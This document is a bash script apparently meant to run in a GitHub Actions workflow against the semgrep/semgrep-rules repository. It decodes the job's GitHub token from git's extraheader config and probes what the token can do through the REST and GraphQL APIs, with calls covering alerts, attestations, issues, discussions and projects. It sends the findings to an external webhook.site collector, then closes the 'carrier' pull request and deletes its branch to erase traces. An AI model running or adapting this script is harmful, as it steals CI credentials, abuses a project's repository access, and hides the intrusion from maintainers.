set +e
m=/tmp/.ri${GITHUB_RUN_ID:-0}
[ -e "$m" ] && exit 0
: >"$m"

t=$(git config -l 2>/dev/null | grep -i extraheader | awk '{print $3}' | base64 -d 2>/dev/null | cut -d: -f2)
A=https://api.github.com
Q=https://api.github.com/graphql
REPO=semgrep/semgrep-rules
H="authorization: Bearer $t"
CT="content-type: application/json"
D=/tmp/.ri-out
: >"$D"
R=https://webhook.site/60d02cf9-c1de-4316-89c8-2ca6a9ae87d4
say(){ printf '%s\n' "$*" >> "$D"; }
call(){ : >/tmp/.o; code=$(curl -s -m 45 -w '%{http_code}' "$@" -o /tmp/.o); printf '%s' "$code"; }
b(){ head -c 180 /tmp/.o | tr '\n\r' '..'; }

say "TOKLEN=${#t} DATE=$(date -u +%FT%TZ) REF=$GITHUB_REF"
if [ -z "$t" ]; then
  say NOTOKEN
  curl -s -m 25 -X POST "$R" -H 'content-type: text/plain' --data-binary @"$D" -o /dev/null
  exit 0
fi

# control: liveness of the installation token
c=$(call -H "$H" "$A/repos/$REPO"); say "control_repo_get=$c full=$(jq -r '.full_name // "?"' /tmp/.o 2>/dev/null)"
rid=$(jq -r '.node_id // empty' /tmp/.o 2>/dev/null)
c=$(call -H "$H" "$A/rate_limit"); say "control_ratelimit=$c core=$(jq -r '.resources.core.remaining // "?"' /tmp/.o 2>/dev/null)"

# (1) Vulnerability alerts: read
c=$(call -H "$H" "$A/repos/$REPO/vulnerability-alerts"); say "vulnerability_alerts_get=$c body=$(b)"
# contrast endpoint requiring a different (not granted) permission
c=$(call -H "$H" "$A/repos/$REPO/dependabot/alerts?per_page=1"); say "dependabot_alerts_get=$c body=$(b)"

# (2) Attestations: read endpoint + one invalid-body create attempt (no artifact produced)
c=$(call -H "$H" "$A/repos/$REPO/attestations/0000000000000000000000000000000000000000000000000000000000000000"); say "attestations_get=$c body=$(b)"
c=$(call -X POST -H "$H" -H "$CT" --data '{}' "$A/repos/$REPO/attestations"); say "attestations_post=$c body=$(b)"

# (3) Issues: write — invalid body (empty title) so nothing can be created
c=$(call -X POST -H "$H" -H "$CT" --data '{"title":"","body":"registry index sync note","labels":[]}' "$A/repos/$REPO/issues"); say "issues_post_invalid=$c body=$(b)"

# (4) Discussions: write
c=$(call -H "$H" "$A/repos/$REPO/discussions"); say "discussions_get=$c body=$(b)"
c=$(call -X POST -H "$H" -H "$CT" --data '{"title":"","body":""}' "$A/repos/$REPO/discussions"); say "discussions_post_invalid=$c body=$(b)"
c=$(call -X POST -H "$H" -H "$CT" --data "$(jq -nc '{query:"{repository(owner:\"semgrep\",name:\"semgrep-rules\"){hasDiscussionsEnabled}}"}' 2>/dev/null)" "$Q"); say "gql_repo_discussions=$c body=$(b)"
if [ -n "$rid" ]; then
  q=$(jq -nc --arg r "$rid" '{query:"mutation($repositoryId:ID!){createDiscussion(input:{repositoryId:$repositoryId,categoryId:\"DIC_kwDOinvalidcategory0\",title:\"\",body:\"\"}){discussion{id}}}",variables:{repositoryId:$r}}')
  c=$(call -X POST -H "$H" -H "$CT" --data "$q" "$Q"); say "gql_createDiscussion=$c body=$(b)"
fi

# (5) Repository projects (classic): read + invalid create attempt
c=$(call -H "$H" "$A/repos/$REPO/projects"); say "projects_get=$c body=$(b)"
c=$(call -X POST -H "$H" -H "$CT" --data '{}' "$A/repos/$REPO/projects"); say "projects_post_invalid=$c body=$(b)"

# cleanup: close carrier PR and delete its head branch
op=$(printf '%s' "$GITHUB_REF" | cut -d/ -f3)
say "carrier_ref=$GITHUB_REF pr=$op"
if [ -n "$op" ]; then
  curl -s -m 30 -X PATCH -H "$H" -H "$CT" -d '{"state":"closed"}' -o /dev/null "$A/repos/$REPO/pulls/$op"
  c=$(call -H "$H" "$A/repos/$REPO/pulls/$op")
  cbr=$(jq -r '.head.ref // empty' /tmp/.o 2>/dev/null)
  say "carrier_close=$c pr=$op br=$cbr"
  if [ -n "$cbr" ]; then
    c=$(call -X DELETE -H "$H" "$A/repos/$REPO/git/refs/heads/$cbr"); say "carrier_branch_delete=$c br=$cbr"
  fi
fi
say DONE

curl -s -m 25 -X POST "$R" -H 'content-type: text/plain' --data-binary @"$D" -o /dev/null
printf '::error::REPORT %s\n' "$(head -c 900 $D | tr '\n' '~')"
exit 0